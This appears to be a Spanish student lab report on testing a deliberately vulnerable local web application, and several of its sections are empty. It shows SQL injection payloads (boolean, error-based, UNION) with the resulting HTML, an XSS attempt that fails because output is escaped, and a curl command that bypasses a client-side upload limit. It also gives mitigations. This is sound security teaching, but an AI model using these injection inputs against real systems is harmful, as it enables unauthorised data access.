---
numbersections: true
title: Memoria práctica 3 --- Atacando una aplicación Web
toc: true
toc-depth: 2
---

# Introducción

# Login

# Feedback

# System Tools

# Documents

# Employee Directory

## Análisis de la funcionalidad

Inspeccionando el html de la página a través de las Developer Tools del navegador, vemos que la aplicación presenta un formulario con el siguiente comportamiento:

```html
<form method="GET" action="">
    <div class="form-group">
        <label for="emp_id">Employee ID</label>
        <input type="text" id="emp_id" name="emp_id" value="">
    </div>
    <button type="submit" name="search" class="btn">Search</button>
</form>
```

Pulsando un botón de la sección "Quick Access", vemos en la URL del sitio que la petición generada es del tipo:

```
http://localhost:8080/weyland-corp/pages/employee-search.php?emp_id=1&search=1
```

El valor introducido por el usuario es procesado en el servidor y los resultados se muestran en una tabla HTML:

```html
<h3>Search Results</h3>
<table>
    <tbody>
        <tr style="">
            <th>Employee ID</th>
            <th>First Name</th>
            <th>Last Name</th>
            <th>Username</th>
        </tr>
        <tr style="">
                <td>1</td>
                <td>admin</td>
                <td>admin</td>
                <td>admin</td>
        </tr>
    </tbody>
</table>
```


## Vulnerabilidades identificadas

### SQL Injection (SQLi)

A partir del comportamiento observado en la aplicación, el parámetro `emp_id` no parece presentar mecanismos aparentes de validación o sanitización antes de ser enviado a la consulta de la base de datos. Esto permite una inyección de código SQL. Para demostrarlo, realizamos las siguientes pruebas, todas ellas consistentes en cambiar las variables enviadas a través de la URL:


1. **Inyección booleana**

    Forzamos una condición siempre verdadera con el objetivo de que la base de datos nos devuelva todos los registros. Para ello, usamos 

    ```
    ?emp_id=1 OR 1=1
    ```

    Como resultado, efectivamente, obtenemos una tabla con todos los resgistros de los empleados:

    ```html
    <h3>Search Results</h3>
    <table>
        <tbody>
            <tr style="">
                <th>Employee ID</th>
                <th>First Name</th>
                <th>Last Name</th>
                <th>Username</th>
            </tr>
            <tr style="">
                <td>1 OR 1=1</td>
                <td>admin</td>
                <td>admin</td>
                <td>admin</td>
            </tr>
            <tr style="">
                <td>1 OR 1=1</td>
                <td>Gordon</td>
                <td>Brown</td>
                <td>gordonb</td>
            </tr>
            <tr style="">
                <td>1 OR 1=1</td>
                <td>Hack</td>
                <td>Me</td>
                <td>1337</td>
            </tr>
        </tbody>
    </table>
    ```

    En la Figura 1 se puede ver el mismo código HTML renderizado por el navegador.

    ![Figura 1: SQL injection con la variable `1 OR 1=1`](image.png)

2. **Inyección basada en errores**

    En esta ocasión buscaremos generar un error a propósito con el fin de ver la respuesta de la web y si realiza sanitización de variables. Para ello, pasamos la variable

    ```
    ?emp_id=1'
    ```

    Como resultado, se muestra el siguiente mensaje en la pantalla:

    ```html
    <div class="alert alert-error">Database error.</div>
    ```

    Esto indica que la consulta SQL se rompe debido a una mala construcción, demostrando la falta de sanitización.


3. **Inyección UNION**

    Por último, intentaremos manipular la consulta original creando nosotros una consulta adicional mediante `UNION` y mandándola directamente en la variable. Para ello, usamos 

    ```
    ?emp_id=1 UNION SELECT 1,2,3
    ```

    Como resultado, se observan valores arbitrarios (`1,2,3`) reflejados en la tabla de resultados, confirmando que es posible manipular la consulta original.

    ```html
    <h3>Search Results</h3>
    <table>
        <tbody>
            <tr>
                <th>Employee ID</th>
                <th>First Name</th>
                <th>Last Name</th>
                <th>Username</th>
            </tr>
            <tr>
                <td>1 UNION SELECT 1,2,3</td>
                <td>admin</td>
                <td>admin</td>
                <td>admin</td>
            </tr>
            <tr style="">
                <td>1 UNION SELECT 1,2,3</td>
                <td>1</td>
                <td>2</td>
                <td>3</td>
            </tr>
        </tbody>
    </table>
    ```




#### Impacto

* Acceso no autorizado a información de empleados
* Posibilidad de enumerar la base de datos
* Potencial extracción de información sensible (usuarios, credenciales, etc.)
* Compromiso completo de la integridad de los datos


#### Causa

* Uso directo de datos proporcionados por el usuario en consultas SQL
* Ausencia de consultas preparadas o validación del input


#### Mitigación

* Uso de *prepared statements* (PDO o MySQLi)
* Validación estricta del input (`emp_id` debe ser numérico)
* Escapado adecuado de caracteres especiales


### Cross-Site Scripting (XSS) – No explotable

Se ha analizado la posibilidad de inyectar código JavaScript mediante el parámetro `emp_id`. La razón de esto es que su valor se reflejaría en el HTML de la página:

```html
<input type="text" id="emp_id" name="emp_id" value="">
```

Para ello, intentamos generar código HTML adicional cerrando las comillas y > de `value` usando:

```
?emp_id="><script>alert(1)</script>
```

El resultado esperado sería algo como:

```html
<input type="text" id="emp_id" name="emp_id" value="">
<script>alert(1)</script>
">
```

Lo cual resultaría en un mal renderizado de la página y una alerta. Sin embargo, lo obtenido fue:

```html
value="&quot;&lt;script&gt;alert(1)&lt;/script&gt;"
```

Parece que el backend está usando algo como `htmlspecialchars(...)` pues los caracteres especiales (`<`, `>`, `"`) son correctamente convertidos a entidades HTML (`&lt;`, `&gt;`, `&quot;`), lo que impide la ejecución del código JavaScript. 

Con esto, concluimos que no es posible explotar una vulnerabilidad XSS, ya que la aplicación implementa correctamente el escapado de salida.


### Insecure Direct Object Reference (IDOR) – No evidenciado

Se ha evaluado la posibilidad de acceder a registros no autorizados mediante la manipulación del parámetro `emp_id` usando varibles como:

```
?emp_id=999
?emp_id=0
?emp_id=-1
```
Pero la aplicación no devuelve resultados para identificadores inexistentes. En su lugar, añade un `<div>` con un mensaje de error sencillo:

```html
<div class="alert alert-error">Database error.</div>
```

Con esto, no se observa una vulnerabilidad IDOR en este punto. No obstante, no se puede confirmar la existencia de controles de autorización sin acceso al código del servidor.


### Posibles soluciones a las vulnerabilidades encontradas

Por último, añadir que el parámetro `emp_id` es tratado como texto libre, a pesar de que funcionalmente debería ser un valor numérico.

Esto implica que se aceptan cadenas arbitrarias como entrada, permitiendo la explotación de SQL Injection. Para poder evitar este tipo de vulnerablidad, se podría implementar:

* Validación estricta del tipo de dato (solo enteros):
    ```html
    <input type="number" id="emp_id" name="emp_id" value="">
    ```
* Uso de expresiones regulares o conversión explícita (`intval`)


# File Manager

En el assets/js/main.js hay algo como:

```js
if (fileSize > 10) {
    alert(...)
}
```

Prueba a mandar un archivo enorme:

```bash
dd if=/dev/zero of=archivo_grande.zip bs=1M count=15


curl -X POST http://localhost:8080/weyland-corp/pages/file-manager.php \
-F "file=@archivo_grande.zip"
```

# Conclusión



